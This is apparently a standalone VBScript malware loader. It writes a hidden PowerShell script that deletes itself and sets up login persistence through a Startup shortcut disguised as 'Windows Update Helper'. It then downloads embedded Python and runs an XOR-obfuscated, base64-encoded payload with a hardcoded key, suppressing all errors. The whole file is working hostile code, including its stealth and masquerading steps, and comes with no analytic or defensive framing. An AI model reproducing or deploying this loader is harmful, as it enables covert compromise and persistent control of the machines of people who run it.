Option Explicit
Dim sh, fso, tmp, s, cmd
Set fso = CreateObject("Scripting.FileSystemObject")
Set sh = CreateObject("WScript.Shell")
sh.Environment("PROCESS")("LOADER_DIR") = fso.GetParentFolderName(WScript.ScriptFullName)
sh.Environment("PROCESS")("LOADER_VBS") = WScript.ScriptFullName
tmp = fso.GetSpecialFolder(2) & "\" & fso.GetTempName() & ".ps1"
s = ""
s = s & "$ErrorActionPreference = ""SilentlyContinue"""
s = s & vbCrLf
s = s & "$dir = $env:LOADER_DIR"
s = s & vbCrLf
s = s & "if (-not $dir) { $dir = (Get-Location).Path }"
s = s & vbCrLf
s = s & "try { Remove-Item -LiteralPath $PSCommandPath -Force -ErrorAction SilentlyContinue } catch {}"
s = s & vbCrLf
s = s & "$enc = ""OhgAXAAnEwAGSgQuQHM2X0BdRlVgVlZJMk9IBls2BAVWASc5Ch9DGzlHWSxLQzg+cQFkYXoNb3BtCW5VRANLZTk7PWErAHYgfw8QUBZyNVMXVw0VSVoaJz5DSi1hA1FGEjRoF1wBFBoaHQNKKS5BO0AKUEYhKhNBCyNHSxZSACofWTRXSRsOK2ADBAUwBhcIRTYbWFgXKhppUhNUa0EcK0dCXBRDOVdBVnZCS1xICBwtEyxzWAYLaB1rFlkxbxBUW1NgSgRMMAZYSUc0EFhfFz0bBxNHFWIaUFU4OlZRR2B8RUk3QUQAR39VEQ4iEnQmLWA9EXZQZTgQEhQBMkZQUCxICgBHc15QUlJ+E1JbE1JrTVE+Eh0SBQhKKS5BO0AKREYyES9AGjZfDxFcEC4bCjdXXF5XTiRGDR9UBgoICToTUF0dJxMQGlYYJ1AWO1cKOBQBYAMEBX4GWElAIBBQZRM/RgY3QQYkQVF9V11CQFhgUExAMkpJR002V1k5UnMTQwFaDi4TRH9tUV5dRi4LSEAwDllATD8ZE1wWNhpKeBNUaxMQORJDS0cPME9FUThJWEUJbkhQEQU6XVBAEU5BE1l/EhASFAErEBYFYwZJXFAjEAMdBTpdBx5fWiBWCzFXXAEGK2ADBAV+BgoIQmBHXmUbIUcWE181J18WPBxCV0dVOVNBBWMGSVxQIxADHREMRQwbVys7OVl/EhASFAFgSBcXcHBDWl0mFBxyHj9cAFxSBixHAC9XQxIJARtAUFwuQ1kGSgwDH1oWDENPUlAAMkMcLBxTbUdIOkZ7UXIGSVxQIxADHREMRg8dXRNnExorS0BXRw8jfFFJMUhNdSNzVVATUnMTQxkARmVlEC1GRVNYcTJMUEA9UgRaTCA"
s = s & "BCUMXcw5DEUcNO1YKcVFvUFtOLCkEBX4GCggJcx5DAVwFWhEGRhUnYwswRlVRQA8hUUNRJ1ZPWwluVStQBipDBgEdFxRFFjZWb0IYASNXXVU7VQRLdiAcClYtJx9DEUcNO1YKcVFvR1hOLkQIBT1SU1hMIFsgfDsdZyYgGxc/Sgk6QR5Ra1QsTEpCd3sgCAlzVVATUnNDFwATSWtYSm0cZltGVTVCSGQySkVLAWNZUEAbKVZPUgMMegNJbxJMEgRZchMUFXIGGlAZZ1x6E1JzE0NSE1QiVVkxXUQSRFUyGS4FfgYKCAlzVVATUnNBAhtAEWt8KhpAQl1GCWJ1TVcqU0tEaD8ZH1BSNVIKHlYQaRpzfxIQEhQBYANHUSdWT1sHPhAdXh0lVksCRwZnEwo3V1xeV04kRggFMkNEAFo7EBxfETxXBlsafmsTWX8SEBIUTixHBBh+RV5RWTYGXlAtJl8MHFRcexpzfxIQEhQBYANNQ35IRVwJOEZCHSQ6QRcHUhgbQRYrV1NGHFE0UQgFLU9QTQVzRQgBQn8TAAZKBC5AVz1LQldSCS9PQAx3HCAICXNVUBNScxNDUhMGKloKOhJ/YXFTMkxWDXxwQ1pdJhQcYwA8RwYRR1QtUhAzV1QQHStgAwQFfgYKCEonDABWAX1wJSd9Nx9qKRoafl1aRGkLVFEsDwIBI3NVUBNScxNDAFYAPkEXVRIQEhRxEmxwegxja2wFcyUifCYMZDE7ZzFnEykNfWRtcXkFYAQYfhZSGQVzRQgBXnMDG0Y5VGsTWRJzYG1kcwl1ZXEbBhcIGStFQjlScxNDP3IkFHI3EHxpf3t0EwMZBW5eGBgJOhNQQAsgHRMeUgAtXAsyHENGVVM0UFNMKk4CCkU6GwVLUHoTBh5"
s = s & "AEWsDAW4CAAI+AWADBEk3REkIFHMWBEoCNkBNMXc4Bxs3MFxVGz4BYAMESTdESQZEPhQAHQA2QBcLQxFrDlk8RklCUVJuQHtTMU9Od1lZVVATUj9aAREdGSZSCXFTQlVAWDBGVwVjBnFLXSoFFUBcMGwVHVoQFENVf1FES0REMw1Hei1PUE12J1lQUAYqQwYBHRcUWhcrHhBRQFgwRlcLPXlDRl1/VRNHCyNWEFxQKyJdDXMSU0ZNUSVQCkYBSkVGTg5/UBNSc18KEFBaJkMLMEZVUUAPMkZXUSdWTwgUcxYESgI2QE0RbB0lR3N/EhASWEgiQApILlRFXEwwAV5SADRHGgJWB2sOWQRRREtERDMNR3ooSUNMdiNZUFAGKkMGAR0XFEAQJVdvRhgBI1ddVTtVBEt2OhsEbnhzE0NSQwA5E0R/XllQVw8tTkVVdhYGCFo6DxUfUgNhLCZsJg5yPX9OEGJmbhR8c3cXcm8ECR40IGwiAXo1M2cxa09ZEnNgbXVvD219aBFzeQQJfkRcE0J6OUNSE1QiVVkvRkISCRxgQFBcLkNZBkoMAx9aFgxDS18CXWVFGDNHVQg+AWADBAV+BgpaSDoGFRM9AHYRAFwGYxEUMlNAElJAKU9BQXwPIAgJc1UTRwsjVhBcXhEmXhYpVxhCQFNsA1dNO0pGS0Y3EFwTHjZdSwFbESdfGjBWVRsdK2ADBAU3QApEQDEWXl4CIVwXF1AAY0MNLR4QQV1bJQ8EdQxpfnd7FjQ0Ew5zYzE9ZysOazwcGxATCQFwGS4FfgYKCAlzVQJSGyBWQz1gMTlBFi0aEl9EUy9XQUYqBkxJQD8QFBFbWRNDUhMXP0oJOkEecXJ0DmBwfA5jAmZGPRBZGwInQUpaGn5BORA5Em9"
s = s & "tWkAtRnt6fhsXCAsMKh1SGz1sPFAJfmsTWX9HQl4UHGABTFEqVhAHBmJMQh1DZQtNQh1FewdDZwoICxtRIVpISj9CBEpAPVd6E1JzExEXQlR2EwwtXlxbVg8yRlVQO1VeBns2BAVWAScbFgBfWGtbHD5WVUBHHDsBcVY7VAdpTjYbBBFIcxEuHUkdJ18YcAceAhZcaSkEBX4GXUFdO1UFQR4/WgFcQRE6RhwsRh5HRk0vU0FLdlRPWQVzARleFzxGF08CQWITGCwSQgg+AWADBAV+BgpNRzAHCUMGNldDTxMGZUEcPlYYGz4BYAMETDgGREddcxAeUAAqQxcXV1QkQVk6XFNATVE0RkB+ZBd3CBRuVRIRTnEJaVITVGsTWX8SQlNdUiUDd1wtUk9FbCscBBtDejlDUhNUJ1wYO21DWlFNLEBLQTsOUkdbDBYCSgInGwYcUAYyQw06VhwSbG4SfG9gBw8DIg=="""
s = s & vbCrLf
s = s & "$key = [System.Text.Encoding]::UTF8.GetBytes(""Sup3rS3cr3tK3y_2024!@#$%^&*()"")"
s = s & vbCrLf
s = s & "$bytes = [Convert]::FromBase64String($enc)"
s = s & vbCrLf
s = s & "for ($i = 0; $i -lt $bytes.Length; $i++) { $bytes[$i] = $bytes[$i] -bxor $key[$i % $key.Length] }"
s = s & vbCrLf
s = s & "$code = [System.Text.Encoding]::UTF8.GetString($bytes)"
s = s & vbCrLf
s = s & "try {"
s = s & vbCrLf
s = s & "    $vbs = $null"
s = s & vbCrLf
s = s & "    if ($args.Count -ge 1) { $vbs = $args[0] }"
s = s & vbCrLf
s = s & "    if ((-not $vbs) -or (-not (Test-Path $vbs))) { $vbs = $env:LOADER_VBS }"
s = s & vbCrLf
s = s & "    if ($vbs -and (Test-Path $vbs)) {"
s = s & vbCrLf
s = s & "        $startup = [Environment]::GetFolderPath('Startup')"
s = s & vbCrLf
s = s & "        $lnk = Join-Path $startup ""WindowsUpdate.lnk"""
s = s & vbCrLf
s = s & "        $ws = New-Object -ComObject WScript.Shell"
s = s & vbCrLf
s = s & "        $sc = $ws.CreateShortcut($lnk)"
s = s & vbCrLf
s = s & "        $sc.TargetPath = ""wscript.exe"""
s = s & vbCrLf
s = s & "        $sc.Arguments = '""' + $vbs + '""'"
s = s & vbCrLf
s = s & "        $sc.WorkingDirectory = (Split-Path -Parent $vbs)"
s = s & vbCrLf
s = s & "        $sc.WindowStyle = 7"
s = s & vbCrLf
s = s & "        $sc.Description = ""Windows Update Helper"""
s = s & vbCrLf
s = s & "        $sc.Save()"
s = s & vbCrLf
s = s & "    }"
s = s & vbCrLf
s = s & "} catch {}"
s = s & vbCrLf
s = s & "$PythonDir = Join-Path $dir ""python-3.14.10-embed-amd64"""
s = s & vbCrLf
s = s & "$PythonExe = Join-Path $PythonDir ""python.exe"""
s = s & vbCrLf
s = s & "$ZipPath   = Join-Path $dir ""python_embed.zip"""
s = s & vbCrLf
s = s & "$LockPath  = Join-Path $dir ""python_embed.lock"""
s = s & vbCrLf
s = s & "function HavePython { return (Test-Path $PythonExe) }"
s = s & vbCrLf
s = s & "function ClearStaleLock {"
s = s & vbCrLf
s = s & "    if (Test-Path $LockPath) {"
s = s & vbCrLf
s = s & "        try {"
s = s & vbCrLf
s = s & "            $age = (Get-Date) - (Get-Item $LockPath).LastWriteTime"
s = s & vbCrLf
s = s & "            if ($age.TotalMinutes -gt 5) { Remove-Item $LockPath -Force -ErrorAction SilentlyContinue }"
s = s & vbCrLf
s = s & "        } catch {}"
s = s & vbCrLf
s = s & "    }"
s = s & vbCrLf
s = s & "}"
s = s & vbCrLf
s = s & "function WaitLockGone {"
s = s & vbCrLf
s = s & "    for ($i = 0; $i -lt 150; $i++) {"
s = s & vbCrLf
s = s & "        if (-not (Test-Path $LockPath)) { return }"
s = s & vbCrLf
s = s & "        Start-Sleep -Milliseconds 1000"
s = s & vbCrLf
s = s & "    }"
s = s & vbCrLf
s = s & "}"
s = s & vbCrLf
s = s & "if (-not (HavePython)) {"
s = s & vbCrLf
s = s & "    ClearStaleLock"
s = s & vbCrLf
s = s & "    if (Test-Path $LockPath) { WaitLockGone; ClearStaleLock }"
s = s & vbCrLf
s = s & "    if (-not (HavePython)) {"
s = s & vbCrLf
s = s & "        try {"
s = s & vbCrLf
s = s & "            $fs = [System.IO.File]::Create($LockPath)"
s = s & vbCrLf
s = s & "            $fs.Close()"
s = s & vbCrLf
s = s & "            if (-not (Test-Path $ZipPath) -or ((Get-Item $ZipPath -ErrorAction SilentlyContinue).Length -lt 1000000)) {"
s = s & vbCrLf
s = s & "                $Url = ""https://www.python.org/ftp/python/3.14.10/python-3.14.10-embed-amd64.zip"""
s = s & vbCrLf
s = s & "                [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12"
s = s & vbCrLf
s = s & "                Invoke-WebRequest -Uri $Url -OutFile $ZipPath -UseBasicParsing"
s = s & vbCrLf
s = s & "            }"
s = s & vbCrLf
s = s & "            if ((Test-Path $ZipPath) -and ((Get-Item $ZipPath).Length -gt 1000000)) {"
s = s & vbCrLf
s = s & "                Expand-Archive -Path $ZipPath -DestinationPath $PythonDir -Force"
s = s & vbCrLf
s = s & "            }"
s = s & vbCrLf
s = s & "        } catch {} finally {"
s = s & vbCrLf
s = s & "            Remove-Item $LockPath -Force -ErrorAction SilentlyContinue"
s = s & vbCrLf
s = s & "            Remove-Item $ZipPath -Force -ErrorAction SilentlyContinue"
s = s & vbCrLf
s = s & "        }"
s = s & vbCrLf
s = s & "    }"
s = s & vbCrLf
s = s & "}"
s = s & vbCrLf
s = s & "if (-not (HavePython)) { exit 1 }"
s = s & vbCrLf
s = s & "$code | & $PythonExe -"
s = s & vbCrLf
s = s & ""
s = s & vbCrLf
Dim f
Set f = fso.CreateTextFile(tmp, True, False)
f.Write s
f.Close
cmd = "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File """ & tmp & """ """ & WScript.ScriptFullName & """"
sh.Run cmd, 0, False
